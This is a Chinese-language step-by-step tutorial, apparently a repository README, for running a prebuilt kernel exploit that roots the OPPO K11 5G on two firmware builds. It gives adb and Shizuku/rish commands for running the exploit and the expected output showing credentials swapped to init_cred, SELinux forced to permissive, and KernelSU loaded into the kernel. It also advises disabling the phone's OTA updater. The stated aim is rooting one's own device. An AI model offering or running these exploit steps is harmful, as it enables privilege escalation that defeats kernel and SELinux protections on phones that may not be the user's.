# OPPO K11 5G（PJC110）GhostLock54 使用教程 — adb shell 版 & Shizuku 版

仓库：https://github.com/CNHanhan/ghostlock54-OPPO-K11-5G
两个版本均已在真机验证通过：`PJC110_15.0.0.2001(CN01)`、`PJC110_15.0.0.2201(CN01)`。

---

## 0. 先选对版本、准备文件

设置 → 关于本机 → 版本号，看是哪一个：

| 系统版本 | 用哪个目录 | 内核 release |
|---|---|---|
| `PJC110_15.0.0.2001(CN01)` | `PJC110_15.0.0.2001(CN01)\` | `5.4.254-qgki-g0be4cd886d85` |
| `PJC110_15.0.0.2201(CN01)` | `PJC110_15.0.0.2201(CN01)\` | `5.4.254-qgki-gbf2b45819983` |

每个版本目录里只需要两个文件：

| 仓库里的文件 | 手机上的目标路径 | SHA-256（2001 / 2201） |
|---|---|---|
| `ghostlock54-k11` | `/data/local/tmp/ghostlock54` | `14413ab3…65ea1c1` / `4f6d8aa1…36f2485` |
| `kernelsu-k11.ko` | `/data/local/tmp/kernelsu.ko` | `1477e48a…c4dfc4` / `1a00c1e9…79297d9` |

完整校验值见仓库 `README.md`。**两个版本必须用各自目录里的文件，不要混用**（模块 vermagic 不同，混用会 `Exec format error`）。

原理一句话：用 CVE-2026-43499（futex PI 越界写）把当前进程的 cred 换成内核 `init_cred`、SELinux 置 permissive，
然后把内嵌的 `kernelsu.ko` 用 `finit_module` 加载进内核；不刷 boot、不碰分区，重启即复原。

---

## 方式一：adb shell（电脑）

### 1.1 打开开发者选项

1. 设置 → 关于本机 → 版本信息 → 连续点击「版本号」7 次，开启开发者选项；
2. 设置 → 其他设置/系统设置 → 开发者选项：
   - 「USB 调试」打开
   - 建议同时打开「禁止权限监控」（ColorOS 会限制部分 shell/Shizuku 操作；测试机上是打开状态）
3. 数据线连电脑，手机弹出「允许 USB 调试吗？」勾选「始终允许」并确定。

电脑装好 platform-tools（`adb` 在 PATH 里）。

### 1.2 推送 + 运行

以 2201 为例（2001 换目录名），在 cmd / PowerShell 里：

```bat
adb devices
adb push "PJC110_15.0.0.2201(CN01)\ghostlock54-k11" /data/local/tmp/ghostlock54
adb push "PJC110_15.0.0.2201(CN01)\kernelsu-k11.ko" /data/local/tmp/kernelsu.ko
adb shell chmod 755 /data/local/tmp/ghostlock54
adb shell sha256sum /data/local/tmp/kernelsu.ko
adb shell -t /data/local/tmp/ghostlock54 -f
```

- `-f` 必须带：会用程序内嵌的 ko 覆盖 `/data/local/tmp/kernelsu.ko`（旧的、别的版本留下的都会被替换）。
- 也可以先做只读验证（不写内核）：`adb shell -t /data/local/tmp/ghostlock54 --leak-only`
  应看到 `Text base derived: 0x…`、`Selinux state: 0x…`、`Task … | Cred …`、`Waiter stack pointer: 0x…` 和 `Leak-only verification passed.`
- 只想要一个临时 root shell（不加载 KernelSU）：`adb shell -t /data/local/tmp/ghostlock54 -s`

### 1.3 成功标志

```
[+] SELinux write_trigger=1 enforce=1->0
[+] SELinux permissive verified
[+] Child task->cred -> init_cred
[+] Child task->real_cred -> init_cred
[+] init_cred uid/gid repaired to 0
[+] [CHILD] uid=0(root) gid=0(root) groups=0(root) context=u:r:kernel:s0
[*] [KSU] overwritten /data/local/tmp/kernelsu.ko (420088 bytes)
[*] [KSU] KernelSU loaded (finit_module)
[+] [KSU] done. Now open KernelSU Manager (me.weishu.kernelsu) ...
```

看到 `KernelSU loaded` 后，装 **KernelSU Manager v3.3.2**（GitHub: tiann/KernelSU Releases），打开 → 给需要的 App 授权 → 在 App 的终端里 `su` 就是 `u:r:ksu:s0` 的 root。

### 1.4 无线 adb（不插线，可选）

开发者选项 → 无线调试 打开，点「使用配对码配对设备」，记下 IP:端口 和 6 位配对码：

```bat
adb pair 192.168.x.x:配对端口      rem 输入配对码，只需一次
adb connect 192.168.x.x:调试端口
adb devices
```

之后 1.2 的命令照常用（`adb push` 等）。手机和电脑要同一 Wi-Fi。

---

## 方式二：Shizuku（全程手机内操作，不用电脑）

思路：Shizuku 用「无线调试」起一个与 adb shell 同权限（uid 2000 / shell 域）的服务；用它的 `rish` 终端 shell 跑 exploit。
非 root 模式下 Shizuku 的 rish shell 就是 uid 2000，与 adb shell 等价，exploit 可以直接跑。

### 2.1 安装

- **Shizuku**：GitHub `RikkaApps/Shizuku` Releases 下载 APK 安装（包名 `moe.shizuku.privileged.api`）。
- **Termux**：F-Droid 或 GitHub `termux/termux-app` Releases 安装。

### 2.2 启动 Shizuku（不用电脑，靠无线调试）

1. 打开开发者选项（同上：连点版本号 7 次），打开「USB 调试」和「无线调试」；
   ColorOS 建议顺手打开「禁止权限监控」。
2. 打开 Shizuku App → 点「通过无线调试启动」。
3. 按页面提示配对：
   - 系统设置 → 无线调试 → 点「使用配对码配对设备」，屏幕/通知里会给一个 6 位配对码；
   - 下拉通知栏，在 Shizuku 的「输入配对码」通知里填入配对码；
   - 回到 Shizuku 点「启动」。
4. Shizuku 显示「正在运行（ADB 模式）」即成功。**每次重启手机后要重新启动 Shizuku。**

（有电脑的话也可用 adb 启动：`adb shell sh /sdcard/Android/data/moe.shizuku.privileged.api/start.sh`）

### 2.3 导出 rish 并在 Termux 里用

1. Shizuku App → 「使用 Shizuku 的终端应用」 → 导出文件 → 选一个目录（比如 `Download`），会得到两个文件：
   `rish`、`rish_shizuku.dex`。
2. 打开 Termux，执行：

```sh
termux-setup-storage            # 首次会弹权限，允许
cd ~
cp /sdcard/Download/rish ~/
cp /sdcard/Download/rish_shizuku.dex ~/
chmod +x rish
./rish
```

3. 进入 rish 后就是装好的 shell 了（`id` 应显示 `uid=2000(shell)`）。

> 两个文件要放在 Termux 的私有目录（`~`/`$HOME`）；Android 14+ 在共享存储里跑 dex 会有权限限制。
> 如果导出到了别的目录，把上面的 `/sdcard/Download/` 换成实际路径。

### 2.4 把 exploit 文件放到 /data/local/tmp 并运行

先通过浏览器 / 下载工具把对应版本目录里的 `ghostlock54-k11` 和 `kernelsu-k11.ko` 下到手机（比如 `/sdcard/Download/`）。
然后在刚才的 rish shell 里：

```sh
cp /sdcard/Download/ghostlock54-k11 /data/local/tmp/ghostlock54
cp /sdcard/Download/kernelsu-k11.ko /data/local/tmp/kernelsu.ko
chmod 755 /data/local/tmp/ghostlock54
sha256sum /data/local/tmp/kernelsu.ko

/data/local/tmp/ghostlock54 -f
```

看到 `[KSU] KernelSU loaded (finit_module)` 和 `[KSU] done. Now open KernelSU Manager ...` 就是成功；
然后装 KernelSU Manager 3.3.2 授权。

- 只读验证：`/data/local/tmp/ghostlock54 --leak-only`
- 只临时 root shell（不加载模块）：`/data/local/tmp/ghostlock54 -s`
- 注意：`rish` 起的 shell 要一直开着 Termux 跑；终端里直接看输出即可（不需要 adb 的 `-t`）。

### 2.5 成功之后

KernelSU 加载后用 KernelSU Manager 授权，`su` 即 root。以后想让 Shizuku 用 root 模式启动也行（Shizuku 里选 root 启动）。
没装 KSU 之前，Shizuku 必须靠无线调试/电脑 adb 启动；重启后要重新启动 Shizuku。

---

## 成功之后：常用操作

- 装 KernelSU Manager **v3.3.2**（与模块 KSU_VERSION 32767 / uapi 7 对齐）。
- 禁用 OTA / 软件商店（在有正常 `pm` 的 shell 里执行，比如普通 adb shell，或 KernelSU 授权后的 `su`）：
  `pm disable-user --user 0 com.oplus.ota`
  `pm disable-user --user 0 com.heytap.market`
  `pm disable-user --user 0 com.android.shell`  ← 不要禁这个
- 恢复：`pm enable --user 0 <包名>`
- 重启手机 = 一切复原（临时 root / SELinux / 模块都不保留），需要再跑一次。

## 常见问题

| 现象 | 处理 |
|---|---|
| `[KSU] kernelsu.ko exists, not overwritten (use -f to force)` | 加 `-f`，或先 `rm /data/local/tmp/kernelsu.ko` |
| `finit_module failed: Exec format error` | 用了别的版本的 ko（2001/2201 vermagic 不同）→ 换对应版本 ko 再 `-f` |
| `KASLR leak failed` | `cat /proc/sys/kernel/perf_event_paranoid`，需 ≤1；ColorOS 测试机默认可跑 |
| 跑到 `Deadlock detected, waiter armed` 后自动重启 | exploit 的 settle 有极小概率调度竞态，重启后重跑即可（与模块无关） |
| `cmd: Can't find service: package` | 正常：那是 exploit 出来的 `u:r:kernel:s0` shell，pm/cmd/am 不可用；禁用包用普通 adb shell 或 KSU 的 su |
| Shizuku 无线调试配对失败 | 确保同一 Wi-Fi、屏幕亮着；开发者选项打开「禁止权限监控」；关掉再开一次无线调试重配 |
| Termux 里 rish 报权限/执行错误 | 确认 `rish` 和 `rish_shizuku.dex` 都在 `$HOME` 且 `chmod +x rish`，用 `./rish` |
| 卡在 root shell 里退不出 | 输入 `exit`；之后 `adb reboot` 或重启手机 |
| 千万别做的事 | 不要 `kill -9` 保活进程；一次开机只跑一个实例；不要用错版本目录的文件 |

## 仓库与下载

https://github.com/CNHanhan/ghostlock54-OPPO-K11-5G

```
git clone git@github.com:CNHanhan/ghostlock54-OPPO-K11-5G.git
```
